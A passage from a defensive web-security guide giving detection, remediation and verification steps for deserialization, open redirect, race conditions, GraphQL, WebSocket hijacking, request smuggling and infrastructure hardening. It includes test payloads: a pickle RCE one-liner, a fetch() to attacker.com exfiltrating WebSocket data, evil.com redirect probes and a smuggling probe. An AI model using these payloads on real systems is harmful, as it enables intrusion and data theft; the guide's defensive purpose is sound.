Remote code execution. Server compromise. In Python: arbitrary code execution via `pickle`. In Java: RCE via Apache Commons Collections, Spring, and other gadget libraries.

### Detection
```bash
# Look for serialized data in cookies, POST bodies, API parameters
# Python pickle: starts with \x80\x04 (pickle protocol 4) or \x80\x02
# Java serialized: starts with \xac\xed\x00\x05 (hex: aced0005) or base64: rO0AB
# PHP: O:8:"stdClass":0:{} pattern

# Check response headers for deserialization hints
# Look for: Content-Type: application/x-java-serialized-object
```

### Remediation

**Python — never unpickle untrusted data:**
```python
# WRONG — never do this with user-supplied data
import pickle
obj = pickle.loads(user_data)

# CORRECT — use JSON for data exchange
import json
obj = json.loads(user_data)

# If you must deserialize, use HMAC signing to verify integrity first
import hmac, hashlib, pickle

SECRET = os.environ['DESERIAL_SECRET'].encode()

def safe_serialize(obj):
    data = pickle.dumps(obj)
    sig = hmac.new(SECRET, data, hashlib.sha256).hexdigest()
    return sig + ':' + data.hex()

def safe_deserialize(payload):
    sig, hex_data = payload.split(':', 1)
    data = bytes.fromhex(hex_data)
    expected = hmac.new(SECRET, data, hashlib.sha256).hexdigest()
    if not hmac.compare_digest(sig, expected):
        raise ValueError("Signature mismatch — tampered data")
    return pickle.loads(data)

# Better: replace pickle with json/msgpack entirely
```

**Java — use safe alternatives:**
```java
// WRONG — ObjectInputStream on untrusted data
ObjectInputStream ois = new ObjectInputStream(inputStream);
Object obj = ois.readObject();  // RCE if gadget chain available

// CORRECT — use Jackson with type constraints
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping(ObjectMapper.DefaultTyping.NONE);  // disable polymorphic typing
MyClass obj = mapper.readValue(jsonString, MyClass.class);

// If ObjectInputStream is unavoidable — use serial-killer / NotSoSerial agent
// Or implement a ValidatingObjectInputStream that allowlists deserializable classes:
// See: Apache Commons IO ValidatingObjectInputStream
```

**PHP — avoid unserialize() on user input:**
```php
// WRONG
$obj = unserialize($_COOKIE['data']);

// CORRECT — use JSON
$obj = json_decode($_COOKIE['data']);

// If unserialize is required, restrict allowed classes (PHP 7+)
$obj = unserialize($data, ['allowed_classes' => ['MyClass', 'SafeClass']]);
// Better: use an empty allowlist to prevent object injection
$obj = unserialize($data, ['allowed_classes' => false]);
```

### Verification
```bash
# Test with ysoserial (Java) or a pickle RCE payload — should be rejected
# Python: submit a pickle payload that calls 'id'
python3 -c "import pickle,os,base64; print(base64.b64encode(pickle.dumps(type('x',(object,),{'__reduce__':lambda s:(os.system,('id',))})())))"
# Submit this as the parameter value — response should NOT contain uid=
```

### Tools
ysoserial (Java gadget chains), pickle-tools, Burp Suite

---

## 13. Open Redirect

### What it is
Open redirect occurs when an application uses a user-controlled URL parameter to redirect the browser without validating the destination. Attackers use open redirects as phishing lures (the redirect URL appears to be from the legitimate domain) and as a bypass for SSRF filters.

### Impact
Phishing lure legitimacy. OAuth token theft via malicious `redirect_uri`. SSRF filter bypass. Credential harvesting via convincing fake login pages.

### Detection
```bash
# Test redirect parameters
curl -I "https://target.com/logout?next=https://evil.com"
curl -I "https://target.com/login?redirect=//evil.com"
curl -I "https://target.com/?url=https://evil.com"

# Common parameter names: next, url, redirect, redirect_uri, return, returnTo, goto, dest, destination
```

### Remediation

**Allowlist-based validation:**
```python
from urllib.parse import urlparse

ALLOWED_DOMAINS = {'example.com', 'www.example.com', 'app.example.com'}

def safe_redirect(url, default='/dashboard'):
    if not url:
        return default
    try:
        parsed = urlparse(url)
        # Relative URLs are safe
        if not parsed.scheme and not parsed.netloc:
            # Ensure it starts with / (not //)
            if url.startswith('//'):
                return default
            return url
        # Absolute URLs must match allowlist
        if parsed.netloc in ALLOWED_DOMAINS:
            return url
    except Exception:
        pass
    return default
```

```javascript
// Node.js — validate redirect destination
const ALLOWED_HOSTS = new Set(['example.com', 'app.example.com']);

function safeRedirect(url, res) {
    const defaultUrl = '/dashboard';
    try {
        // Allow relative URLs
        if (url && !url.includes('://') && !url.startsWith('//')) {
            return res.redirect(url.startsWith('/') ? url : `/${url}`);
        }
        const parsed = new URL(url);
        if (ALLOWED_HOSTS.has(parsed.hostname)) {
            return res.redirect(url);
        }
    } catch (e) {}
    return res.redirect(defaultUrl);
}
```

**Use path-only redirects where possible:**
```python
# Instead of redirecting to a full URL, only redirect to a path
next_path = request.args.get('next', '/dashboard')
# Strip scheme and host — only keep path
from urllib.parse import urlparse
parsed = urlparse(next_path)
safe_path = parsed.path or '/dashboard'
return redirect(safe_path)
```

### Verification
```bash
# External redirect should be blocked
curl -I "https://target.com/login?next=https://evil.com"
# Expected: redirect to /dashboard or /login, not to evil.com

# Protocol-relative redirect should be blocked
curl -I "https://target.com/login?next=//evil.com"
# Expected: same
```

---

## 14. Business Logic Flaws

### What it is
Business logic flaws are vulnerabilities in the application's workflow and rules rather than in its code implementation. They cannot be found by scanners — they require understanding what the application is supposed to do and testing what happens when those rules are violated.

### Impact
Price manipulation. Coupon abuse. Account limit bypass. Unauthorized feature access. Financial fraud. Race condition exploitation for double-spend.

### Detection
```
Manual testing approach:
1. Map all user flows that involve state changes or monetary value
2. Test negative values, zero, large numbers, decimal manipulation
3. Test flow steps out of order (skip step 2, go directly to step 3)
4. Test applying the same discount/coupon multiple times
5. Test actions that should require prior conditions without meeting them
```

### Remediation

**Server-side validation for all business rules:**
```python
# Example: e-commerce order validation
def process_order(user, items, coupon_code):
    # WRONG: trust client-submitted price
    total = request.json['total']  # never do this

    # CORRECT: recalculate everything server-side
    total = sum(
        get_current_price(item['id']) * item['quantity']  # fetch price from DB
        for item in items
    )

    # Validate coupon server-side
    if coupon_code:
        coupon = Coupon.query.filter_by(code=coupon_code, used=False).first()
        if not coupon or coupon.is_expired():
            raise ValueError("Invalid or expired coupon")
        if coupon.user_id and coupon.user_id != user.id:
            raise ValueError("Coupon not valid for this account")
        discount = calculate_discount(coupon, total)
        total -= discount
        coupon.mark_used(user.id)  # mark as used atomically

    # Validate totals are sane
    if total < 0:
        raise ValueError("Invalid total")

    return create_order(user, items, total)
```

**Idempotency keys — prevent duplicate operations:**
```python
import uuid

@app.route('/api/transfer', methods=['POST'])
def transfer():
    idempotency_key = request.headers.get('Idempotency-Key')
    if not idempotency_key:
        return jsonify({'error': 'Idempotency-Key header required'}), 400

    # Check if this key was already processed
    existing = Transfer.query.filter_by(idempotency_key=idempotency_key).first()
    if existing:
        return jsonify(existing.result), 200  # return same result as first call

    # Process transfer
    result = execute_transfer(request.json)

    # Store with idempotency key
    Transfer.create(idempotency_key=idempotency_key, result=result)
    return jsonify(result), 201
```

### Verification
```
Test each business rule manually:
- Negative quantities → server should reject
- Skip payment step → server should not fulfill order
- Expired coupon → server should reject
- Same coupon twice → server should reject second use
- Price manipulation in POST body → server should use DB price, not submitted price
```

---

## 15. Race Conditions

### What it is
Race conditions occur when two or more concurrent requests interact with shared state in an unintended sequence. A "check-then-act" pattern — read a value, make a decision, write a value — is vulnerable when another request can modify the value between the check and the act.

### Impact
Double-spend attacks. Coupon used twice. Balance checks bypassed. Inventory oversold. Privilege escalation via concurrent role assignment.

### Detection
```bash
# Burp Suite Turbo Intruder — send same request 20 times simultaneously
# Use "last-byte synchronization" to maximize race window

# Python — concurrent requests test
import threading, requests

def try_redeem():
    requests.post('https://target.com/redeem', json={'coupon': 'SAVE50'},
                  headers={'Authorization': 'Bearer ...'})

threads = [threading.Thread(target=try_redeem) for _ in range(20)]
[t.start() for t in threads]
[t.join() for t in threads]
# Check how many times the coupon was successfully redeemed
```

### Remediation

**Database-level locking:**
```python
# SQLAlchemy — SELECT FOR UPDATE
from sqlalchemy import select
from sqlalchemy.orm import Session

def redeem_coupon(user_id, coupon_code):
    with Session(engine) as session:
        with session.begin():
            # Lock the coupon row for the duration of the transaction
            coupon = session.execute(
                select(Coupon)
                .where(Coupon.code == coupon_code, Coupon.used == False)
                .with_for_update()  # locks the row
            ).scalar_one_or_none()

            if not coupon:
                raise ValueError("Coupon not available")

            coupon.used = True
            coupon.used_by = user_id
            # Transaction commits here — lock released
```

```sql
-- PostgreSQL: mark used in a single atomic statement
UPDATE coupons
SET used = TRUE, used_by = $1, used_at = NOW()
WHERE code = $2 AND used = FALSE
RETURNING id;
-- If 0 rows returned, coupon was already used (atomic check-and-update)
```

**Mutex locks for in-process races:**
```python
import threading

_lock = threading.Lock()

def update_balance(user_id, amount):
    with _lock:
        balance = get_balance(user_id)
        if balance + amount < 0:
            raise ValueError("Insufficient funds")
        set_balance(user_id, balance + amount)
```

**Redis distributed lock (for multi-process / multi-server):**
```python
import redis
import uuid

r = redis.Redis()

def acquire_lock(resource, timeout=10):
    identifier = str(uuid.uuid4())
    end = time.time() + timeout
    while time.time() < end:
        if r.set(f"lock:{resource}", identifier, nx=True, ex=timeout):
            return identifier
        time.sleep(0.001)
    return None

def release_lock(resource, identifier):
    with r.pipeline() as pipe:
        key = f"lock:{resource}"
        pipe.watch(key)
        if pipe.get(key).decode() == identifier:
            pipe.multi()
            pipe.delete(key)
            pipe.execute()
```

### Verification
```bash
# Send 20 concurrent requests for the same one-time action
# Check database: action should have been completed exactly once
```

---

## 16. Second-Order Vulnerabilities

### What it is
Second-order (stored) vulnerabilities occur when malicious input is stored safely at write time but later retrieved and used in a dangerous context without re-sanitization. The classic example is SQL injection: input stored in the database containing SQL metacharacters, which is later interpolated into a new query.

### Impact
Delayed exploitation. Admin-triggered attacks (admin tools process stored data). Harder to detect than first-order because input appears safe at entry.

### Detection
```
Manual testing approach:
1. Store a payload: username = admin'-- or name = <script>alert(1)</script>
2. Find all places where that stored value is retrieved and used
3. Check: is the value re-sanitized when used in a SQL query? When rendered in HTML? When passed to an OS command?
```

### Remediation

**Sanitize at USE, not just at storage:**
```python
# WRONG — sanitize at storage only
def create_user(username):
    safe_username = sanitize_sql(username)  # "cleaned" at write time
    db.execute(f"INSERT INTO users (name) VALUES ('{safe_username}')")

# Later — treats stored value as safe, but sanitization was incomplete
def get_user_data(username):
    user = db.execute(f"SELECT name FROM users WHERE name = '{username}'")
    # If username was stored with remaining metacharacters, this is exploitable

# CORRECT — parameterized queries at EVERY use
def get_user_data(username):
    cursor.execute("SELECT name FROM users WHERE name = %s", (username,))
```

**Output encoding at render time:**
```python
# Even if data was "sanitized" on input, encode on output
@app.route('/profile/<username>')
def profile(username):
    user = get_user_from_db(username)  # retrieve raw stored value
    # Jinja2 with autoescape=True handles this automatically
    return render_template('profile.html', username=user.display_name)
    # In template: {{ username }} is HTML-encoded regardless of stored content
```

**Audit all data flows:** trace every field from storage to all consumers. Any consumer that uses the data in a new sensitive context needs its own sanitization/parameterization.

---

## 17. Supply Chain Vulnerabilities

### What it is
Supply chain attacks compromise the software build or distribution pipeline: malicious packages, typosquatting, dependency confusion, compromised build servers, or tampered artifacts. The attacker delivers code that runs with the victim's own trust level.

### Impact
Backdoored production deployments. Credential theft at build time. Mass compromise of downstream users if you ship a library.

### Detection
```bash
# Audit dependencies for known vulnerabilities
pip audit                          # Python
npm audit                          # Node.js
mvn dependency-check:check         # Java (OWASP Dependency Check)
bundle audit                       # Ruby

# Check for typosquatting
pip show requsets  # note misspelling — is this a malicious package?

# Verify installed packages match lockfile
pip check
npm ci  # uses package-lock.json exactly, fails on mismatch
```

### Remediation

**Pin all dependencies:**
```bash
# Python — pin exact versions
pip freeze > requirements.txt
# requirements.txt should contain: requests==2.31.0 not requests>=2.0

# Node.js — commit package-lock.json, use npm ci in CI
npm ci  # installs exactly what's in package-lock.json

# Use hash pinning for maximum security
pip install --require-hashes -r requirements.txt
# requirements.txt format with hash:
# requests==2.31.0 --hash=sha256:58cd2187423839...
```

**Verify package integrity:**
```bash
# Python — pip automatically verifies package hashes
# Generate hash-pinned requirements
pip-compile --generate-hashes requirements.in > requirements.txt

# Node.js — enable package provenance verification
npm audit signatures  # verifies npm registry signatures
```

**Dependency confusion attack prevention:**
```bash
# Private package registries — configure scope to prevent public fallback
# .npmrc
@mycompany:registry=https://npm.pkg.github.com
always-auth=true

# pip — use --index-url to restrict to internal registry
pip install --index-url https://pypi.internal.company.com/simple mypackage

# Claim your internal package names on public registries (even with placeholder)
```

**Generate and maintain an SBOM:**
```bash
# Syft — generate SBOM
syft packages dir:. -o spdx-json > sbom.spdx.json

# Grype — scan SBOM against CVE database
grype sbom:sbom.spdx.json
```

### Verification
```bash
# All dependencies should match pinned versions
pip check
npm ci  # fails if package-lock.json doesn't match node_modules

# No known CVEs in dependencies
pip audit
npm audit --audit-level=high
```

### Tools
pip-audit, npm audit, Syft, Grype, OWASP Dependency Check, Dependabot

---

## 18. GraphQL Vulnerabilities

### What it is
GraphQL's flexible query structure introduces unique attack surfaces: introspection leaks the full schema, deeply nested queries cause exponential resource consumption, batching enables brute force, and missing authorization on resolvers creates IDOR-equivalent issues.

### Impact
Schema enumeration. DoS via query complexity. Batched brute force (100 login attempts in one request). IDOR via misconfigured resolvers. Data exfiltration via over-fetching.

### Detection
```bash
# Test introspection
curl -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name } } }"}'

# Test query depth
curl -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ user { friends { friends { friends { friends { id } } } } } }"}'

# Test batching for brute force
curl -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '[{"query":"mutation{login(user:\"a\",pass:\"p1\")}"},{"query":"mutation{login(user:\"a\",pass:\"p2\")}"}]'
```

### Remediation

**Disable introspection in production:**
```python
# graphene (Python)
from graphene import Schema
schema = Schema(query=Query, mutation=Mutation)
# In view:
result = schema.execute(query, context_value=request,
    introspection=False)  # disable introspection in production

# graphql-js (Node.js) — using graphql-disable-introspection rule
const { NoSchemaIntrospectionCustomRule } = require('graphql');
const validationRules = [NoSchemaIntrospectionCustomRule];
```

**Query depth limiting:**
```python
# graphene-django — use graphql-core depth limit
from graphql import validate, build_ast_schema
from graphql.validation.rules.no_unused_variables import NoUnusedVariablesRule

# graphql-depth-limit (Node.js)
const depthLimit = require('graphql-depth-limit');
app.use('/graphql', graphqlHTTP({
    schema,
    validationRules: [depthLimit(5)]  // max 5 levels deep
}));
```

**Query complexity:**
```javascript
// graphql-validation-complexity (Node.js)
const { createComplexityRule, simpleEstimator } = require('graphql-query-complexity');
app.use('/graphql', graphqlHTTP({
    schema,
    validationRules: [
        createComplexityRule({
            maximumComplexity: 1000,
            estimators: [simpleEstimator({ defaultComplexity: 1 })]
        })
    ]
}));
```

**Disable batching or rate-limit per IP:**
```javascript
// Reject array queries (batching)
app.use('/graphql', (req, res, next) => {
    if (Array.isArray(req.body)) {
        return res.status(400).json({ error: 'Batched queries not allowed' });
    }
    next();
});
```

**Authorization at resolver level:**
```python
# Every resolver must check authorization — never rely on schema alone
def resolve_user(root, info, id):
    user = User.objects.get(id=id)
    if info.context.user != user and not info.context.user.is_admin:
        raise GraphQLError("Unauthorized")
    return user
```

---

## 19. WebSocket Vulnerabilities

### What it is
WebSocket connections are established via an HTTP upgrade request, which does carry cookies but is not subject to the same-origin policy for the upgrade itself. Vulnerabilities include: missing authentication on WebSocket connections, cross-site WebSocket hijacking (CSWSH), and missing message validation allowing injection attacks.

### Impact
CSWSH — attacker page establishes WebSocket connection as the victim, reading their data stream. Missing auth — unauthenticated data access. Missing message validation — JSON injection, XSS through WebSocket messages.

### Detection
```bash
# Test if WebSocket accepts connection without authentication token
wscat -c "wss://target.com/ws"
# If connected without auth header — unauthenticated WebSocket

# Test CSWSH — create PoC page on attacker domain:
# var ws = new WebSocket('wss://target.com/ws');
# ws.onmessage = function(e) { fetch('https://attacker.com/?data=' + e.data); }
# If victim visits this page and their data streams to attacker — CSWSH confirmed
```

### Remediation

**Authenticate on connection:**
```python
# FastAPI WebSocket — verify token at connection time
from fastapi import WebSocket, WebSocketDisconnect
from jose import jwt

@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket):
    # Extract token from query param or subprotocol
    token = websocket.query_params.get('token')
    if not token:
        await websocket.close(code=1008)
        return

    try:
        payload = jwt.decode(token, SECRET_KEY, algorithms=['HS256'])
        user_id = payload['sub']
    except Exception:
        await websocket.close(code=1008)
        return

    await websocket.accept()
    # Now handle authenticated messages
```

```javascript
// Node.js / ws library — verify on upgrade
const WebSocket = require('ws');
const wss = new WebSocket.Server({ noServer: true });

server.on('upgrade', (req, socket, head) => {
    const token = new URL(req.url, 'wss://base').searchParams.get('token');
    try {
        const payload = jwt.verify(token, process.env.JWT_SECRET);
        wss.handleUpgrade(req, socket, head, (ws) => {
            ws.userId = payload.sub;
            wss.emit('connection', ws, req);
        });
    } catch (e) {
        socket.destroy();
    }
});
```

**Validate Origin header (CSWSH prevention):**
```python
ALLOWED_ORIGINS = {'https://app.example.com', 'https://www.example.com'}

@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket):
    origin = websocket.headers.get('origin', '')
    if origin not in ALLOWED_ORIGINS:
        await websocket.close(code=1008)
        return
    # ... proceed
```

**Validate and sanitize all messages:**
```python
import json
from pydantic import BaseModel, ValidationError

class ChatMessage(BaseModel):
    type: str
    content: str  # max length enforced by pydantic

async def handle_message(websocket, raw_data):
    try:
        data = json.loads(raw_data)
        msg = ChatMessage(**data)  # validates schema and types
    except (json.JSONDecodeError, ValidationError):
        await websocket.send_text(json.dumps({'error': 'Invalid message format'}))
        return
    # Process validated message
```

---

## 20. HTTP Request Smuggling

### What it is
HTTP request smuggling exploits discrepancies between how a front-end proxy and back-end server parse HTTP/1.1 message boundaries (`Content-Length` vs `Transfer-Encoding: chunked`). When they disagree on where one request ends, the "leftover" bytes are prepended to the next user's request, allowing cache poisoning, session hijacking, and WAF bypass.

### Impact
Hijack other users' requests. Bypass WAF and security controls. Web cache poisoning. Capture other users' HTTP headers (including session tokens). Request queue desync attacks.

### Detection
```bash
# Use HTTP Request Smuggler Burp extension for automated detection
# Manual: send CL.TE smuggling probe
# POST / HTTP/1.1
# Host: target.com
# Content-Length: 6
# Transfer-Encoding: chunked
#
# 0
#
# X

# If the 'X' causes the next request to behave differently — smuggling confirmed
```

### Remediation

**Nginx — normalize requests before forwarding:**
```nginx
# nginx.conf — proxy configuration
proxy_http_version 1.1;                  # use HTTP/1.1 to upstream
proxy_set_header Connection "";          # normalize connection header
# Nginx strips Transfer-Encoding: chunked by default in proxy mode
# Ensure: no keepalive to upstream in configs that use upstream {} blocks
keepalive_requests 100;
```

**Use HTTP/2 end-to-end:**
```nginx
# HTTP/2 does not have TE/CL ambiguity — use H2 where possible
server {
    listen 443 ssl http2;
    # ... force H2 upstream too when backend supports it
    grpc_pass h2://backend:8080;
}
```

**Application server — reject ambiguous requests:**
```
# For Gunicorn (Python):
# gunicorn.conf.py
limit_request_line = 8190
limit_request_fields = 100
limit_request_field_size = 8190
# Gunicorn uses httptools which rejects requests with both CL and TE headers

# Node.js — use http2 module or ensure express/fastify reject dual-header requests
```

**Keep front-end and back-end server versions consistent:**
```bash
# Audit HTTP parser versions across the stack
# Front-end (nginx) version: nginx -v
# Back-end versions: node --version, python --version, gunicorn --version
# Ensure both use RFC 7230-compliant parsers — check CVEs for HTTP parsing bugs
```

---

# PART TWO — AUTHENTICATION & SESSION

---

## 21. Session Fixation / Hijacking

### What it is
**Session fixation** — attacker sets the victim's session ID before login; after the victim authenticates, the attacker uses the known ID. **Session hijacking** — attacker steals an established session ID via XSS, network sniffing, or prediction.

### Remediation
```python
# Python / Flask — regenerate session on login
@app.route('/login', methods=['POST'])
def login():
    user = authenticate(request.form['username'], request.form['password'])
    if not user:
        return render_template('login.html', error='Invalid credentials')
    session.clear()  # clear any existing session data (including attacker-set data)
    session['user_id'] = user.id  # new session created with new ID
    return redirect('/dashboard')

# Secure cookie settings
app.config.update(
    SESSION_COOKIE_SECURE=True,       # HTTPS only
    SESSION_COOKIE_HTTPONLY=True,     # no JS access
    SESSION_COOKIE_SAMESITE='Strict', # CSRF protection
    PERMANENT_SESSION_LIFETIME=timedelta(hours=1)
)
```

```bash
# Nginx — set Secure and HttpOnly on cookies
# For proxy-set cookies, use proxy_cookie_flags
proxy_cookie_flags ~ secure httponly samesite=strict;
```

---

## 22. Brute Force

### Remediation
```python
# Flask-Limiter — rate limit login endpoint
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address

limiter = Limiter(app, key_func=get_remote_address)

@app.route('/login', methods=['POST'])
@limiter.limit("5 per minute")
@limiter.limit("20 per hour")
def login():
    ...

# Account lockout with Redis
r = redis.Redis()

def check_lockout(username):
    attempts = int(r.get(f"login_attempts:{username}") or 0)
    if attempts >= 10:
        raise Exception("Account locked for 15 minutes")

def record_failed_attempt(username):
    key = f"login_attempts:{username}"
    r.incr(key)
    r.expire(key, 900)  # 15 minutes

def clear_attempts(username):
    r.delete(f"login_attempts:{username}")
```

```nginx
# Nginx — rate limit login by IP
limit_req_zone $binary_remote_addr zone=login:10m rate=5r/m;
location /login {
    limit_req zone=login burst=3 nodelay;
    proxy_pass http://backend;
}
```

---

## 23. Password Reset Flaws

### Remediation
```python
import secrets
from datetime import datetime, timedelta

def generate_reset_token(user):
    token = secrets.token_urlsafe(32)
    expiry = datetime.utcnow() + timedelta(minutes=15)
    # Store hash of token (never the raw token)
    import hashlib
    token_hash = hashlib.sha256(token.encode()).hexdigest()
    PasswordReset.create(
        user_id=user.id,
        token_hash=token_hash,
        expires_at=expiry,
        used=False
    )
    return token  # send raw token in email

def use_reset_token(token, new_password):
    import hashlib
    token_hash = hashlib.sha256(token.encode()).hexdigest()
    reset = PasswordReset.query.filter_by(
        token_hash=token_hash,
        used=False
    ).first()

    if not reset or reset.expires_at < datetime.utcnow():
        raise ValueError("Token invalid or expired")

    # Mark as used immediately (one-time use)
    reset.used = True
    db.session.commit()

    # Update password
    user = User.query.get(reset.user_id)
    user.password_hash = hash_password(new_password)
    db.session.commit()

    # Invalidate all existing sessions
    invalidate_all_sessions(user.id)
```

---

## 24. OAuth Vulnerabilities

### Remediation
```python
# PKCE (Proof Key for Code Exchange) — required for public clients
import hashlib, secrets, base64

def generate_pkce():
    verifier = secrets.token_urlsafe(43)  # 43-128 chars
    challenge = base64.urlsafe_b64encode(
        hashlib.sha256(verifier.encode()).digest()
    ).decode().rstrip('=')
    return verifier, challenge

# State parameter — prevent CSRF on OAuth callback
def start_oauth():
    state = secrets.token_urlsafe(16)
    session['oauth_state'] = state
    verifier, challenge = generate_pkce()
    session['pkce_verifier'] = verifier
    auth_url = (
        f"https://auth.example.com/authorize?"
        f"client_id=APP_ID&response_type=code"
        f"&redirect_uri=https://app.example.com/callback"
        f"&state={state}"
        f"&code_challenge={challenge}&code_challenge_method=S256"
    )
    return redirect(auth_url)

def oauth_callback():
    # Verify state
    if request.args.get('state') != session.get('oauth_state'):
        abort(400, "State mismatch — possible CSRF")

    # Exchange code with verifier
    code = request.args.get('code')
    token_response = requests.post('https://auth.example.com/token', data={
        'grant_type': 'authorization_code',
        'code': code,
        'redirect_uri': 'https://app.example.com/callback',
        'client_id': 'APP_ID',
        'code_verifier': session.get('pkce_verifier')
    })
```

**Validate redirect_uri strictly:**
```
# Never allow wildcards or partial matches in redirect_uri
# Allowlist exact URIs only — https://app.example.com/callback
# NOT: https://app.example.com/* or https://*.example.com/callback
```

---

## 25. API Key Exposure

### Remediation
```bash
# Rotate exposed key immediately — this is step zero
# Then:

# 1. Use environment variables, never hardcode
export API_KEY="sk-live-..."
# In code: api_key = os.environ['API_KEY']

# 2. Secret scanning — add to CI
# .github/workflows/secret-scan.yml
# trufflehog (scans git history)
trufflehog git file://. --only-verified

# gitleaks
gitleaks detect --source . --verbose

# 3. Add .gitignore entries for secret files
echo ".env" >> .gitignore
echo "*.pem" >> .gitignore
echo "credentials.json" >> .gitignore
echo "secrets.yaml" >> .gitignore

# 4. Use a secrets manager
# AWS Secrets Manager
aws secretsmanager get-secret-value --secret-id prod/myapp/api_key

# HashiCorp Vault
vault kv get -field=api_key secret/myapp

# 5. Rotate keys on a schedule — 90 days max for most services
```

---

# PART THREE — INFRASTRUCTURE & NETWORK

---

## 26. SSL/TLS Misconfigurations

### Remediation

**Nginx — strong cipher suite configuration:**
```nginx
# /etc/nginx/conf.d/ssl.conf
ssl_protocols TLSv1.2 TLSv1.3;
ssl_ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305;
ssl_prefer_server_ciphers off;
ssl_session_timeout 1d;
ssl_session_cache shared:SSL:10m;
ssl_session_tickets off;
ssl_stapling on;
ssl_stapling_verify on;
add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;
```

**Apache:**
```apache
# /etc/apache2/conf-available/ssl-hardening.conf
SSLProtocol -all +TLSv1.2 +TLSv1.3
SSLCipherSuite ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384
SSLHonorCipherOrder off
SSLSessionTickets off
Header always set Strict-Transport-Security "max-age=63072000; includeSubDomains; preload"
```

### Verification
```bash
# Test with testssl.sh
testssl.sh --severity HIGH https://target.com

# Check grade with sslyze
sslyze --regular target.com

# Confirm TLS 1.0/1.1 are rejected
openssl s_client -connect target.com:443 -tls1 2>&1 | grep "handshake failure"
openssl s_client -connect target.com:443 -tls1_1 2>&1 | grep "handshake failure"
```

---

## 27. HTTP Security Headers

### Remediation

**Nginx — complete security header set:**
```nginx
# Add to server block or http block
add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;
add_header X-Frame-Options "DENY" always;
add_header X-Content-Type-Options "nosniff" always;
add_header Referrer-Policy "strict-origin-when-cross-origin" always;
add_header Permissions-Policy "geolocation=(), microphone=(), camera=(), payment=()" always;
add_header Content-Security-Policy "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none';" always;
```

**Node.js — helmet middleware (covers all headers):**
```javascript
const helmet = require('helmet');
app.use(helmet({
    hsts: { maxAge: 63072000, includeSubDomains: true, preload: true },
    frameguard: { action: 'deny' },
    noSniff: true,
    referrerPolicy: { policy: 'strict-origin-when-cross-origin' },
    contentSecurityPolicy: {
        directives: {
            defaultSrc: ["'self'"],
            scriptSrc: ["'self'"],
            objectSrc: ["'none'"],
            frameAncestors: ["'none'"]
        }
    }
}));
```

### Verification
```bash
curl -I https://target.com | grep -E "Strict-Transport|X-Frame|X-Content-Type|Content-Security|Referrer"
# All headers should be present

# Online check
securityheaders.com/?q=https://target.com
```

---

## 28. Directory Traversal / Exposed Files

### Remediation
```nginx
# Nginx — deny dot files and sensitive paths
location ~ /\. { deny all; return 404; }
location ~* \.(git|env|bak|sql|log|config)$ { deny all; return 404; }
location = /.git/config { deny all; return 404; }
location = /.env { deny all; return 404; }

# Disable directory listing
autoindex off;
```

```apache
# Apache — deny sensitive files
<Files ".env">
    Require all denied
</Files>
<Files ".git">
    Require all denied
</Files>
Options -Indexes   # disable directory listing
```

```bash
# Check for exposed sensitive files
curl https://target.com/.env
curl https://target.com/.git/config
curl https://target.com/backup.sql
# All should return 403 or 404
```

---

## 29. Exposed Admin Interfaces

### Remediation
```nginx
# Nginx — restrict admin by IP allowlist
location /admin {
    allow 10.0.1.0/24;      # office subnet
    allow 192.168.1.50;     # specific admin IP
    deny all;
    proxy_pass http://backend;
}
```

```bash
# UFW — require VPN for admin ports
ufw deny from any to any port 8080   # block external admin port
ufw allow from 10.8.0.0/24 to any port 8080  # VPN subnet only
```

**Move admin to a non-standard path — not /admin, /wp-admin, /phpmyadmin:**
```nginx
location /mgmt-7f3k2 {
    # Hard-to-guess path + IP allowlist
    allow 10.0.1.0/24;
    deny all;
    proxy_pass http://backend/admin;
}
```

---

## 30. DNS Security

### Remediation
```bash
# SPF record — authorize your mail servers
# Add TXT record:
v=spf1 include:_spf.google.com ~all

# DKIM — sign outgoing mail
# Generate key pair (OpenDKIM):
opendkim-genkey -t -s mail -d example.com
# Add public key to DNS:
# mail._domainkey.example.com TXT "v=DKIM1; k=rsa; p=<public_key>"

# DMARC — policy for SPF/DKIM failures
# Add TXT record:
_dmarc.example.com TXT "v=DMARC1; p=quarantine; rua=mailto:dmarc@example.com; ruf=mailto:dmarc@example.com; pct=100"

# CAA record — restrict certificate issuance
# example.com CAA 0 issue "letsencrypt.org"
# example.com CAA 0 issuewild ";"  # disable wildcard certs

# DNSSEC — enable at registrar level
# Check DNSSEC status:
dig +dnssec example.com
delv @8.8.8.8 example.com
```

---

## 31. Open Ports and Services

### Remediation
```bash
# Audit open ports
nmap -sV -p- --open localhost

# UFW firewall rules
ufw default deny incoming
ufw default allow outgoing
ufw allow 22/tcp    # SSH — restrict to management IP if possible
ufw allow 80/tcp    # HTTP
ufw allow 443/tcp   # HTTPS
ufw deny 3306/tcp   # MySQL — internal only
ufw deny 5432/tcp   # PostgreSQL — internal only
ufw deny 6379/tcp   # Redis — internal only
ufw deny 27017/tcp  # MongoDB — internal only
ufw enable

# iptables — drop all inbound except established + allowed services
iptables -P INPUT DROP
iptables -P FORWARD DROP
iptables -P OUTPUT ACCEPT
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT
iptables -A INPUT -p tcp --dport 22 -s 10.0.1.0/24 -j ACCEPT  # SSH from office only
iptables -A INPUT -p tcp --dport 443 -j ACCEPT
iptables -A INPUT -p tcp --dport 80 -j ACCEPT
iptables-save > /etc/iptables/rules.v4
```

---

## 32. Default Credentials

### Remediation
```bash
# Audit all services for default credentials
# Check: router admin panel, database root, service dashboards, IoT devices

# PostgreSQL — change default password immediately on install
sudo -u postgres psql
\password postgres   # set strong password

# MySQL
